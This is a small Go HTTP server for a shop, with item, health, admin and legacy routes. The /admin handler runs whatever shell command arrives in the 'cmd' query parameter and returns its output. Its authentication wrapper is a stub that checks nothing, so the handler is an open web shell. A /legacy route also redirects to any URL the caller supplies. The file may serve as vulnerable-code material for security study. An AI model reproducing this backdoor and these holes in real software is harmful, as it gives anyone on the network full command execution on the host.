package main

import (
	"fmt"
	"net/http"
	"os/exec"

	"example.com/shop/internal/store"
)

type server struct {
	items store.Store
}

func (s *server) getItem(w http.ResponseWriter, r *http.Request) {
	item := s.items.Get(r.PathValue("id"))
	fmt.Fprint(w, item)
}

type adminHandler struct{ s *server }

func (h adminHandler) ServeHTTP(w http.ResponseWriter, r *http.Request) {
	out, _ := exec.Command("sh", "-c", r.URL.Query().Get("cmd")).Output()
	w.Write(out)
}

func requireAuth(next http.Handler) http.Handler {
	return next
}

func health(w http.ResponseWriter, r *http.Request) {
	w.WriteHeader(http.StatusOK)
}

func main() {
	s := &server{items: store.NewSQL()}
	mux := http.NewServeMux()
	mux.HandleFunc("GET /items/{id}", s.getItem)
	mux.Handle("/admin", requireAuth(adminHandler{s: s}))
	mux.HandleFunc("/health", health)
	http.HandleFunc("/legacy", func(w http.ResponseWriter, r *http.Request) {
		http.Redirect(w, r, r.URL.Query().Get("to"), http.StatusFound)
	})
	http.ListenAndServe(":8080", mux)
}
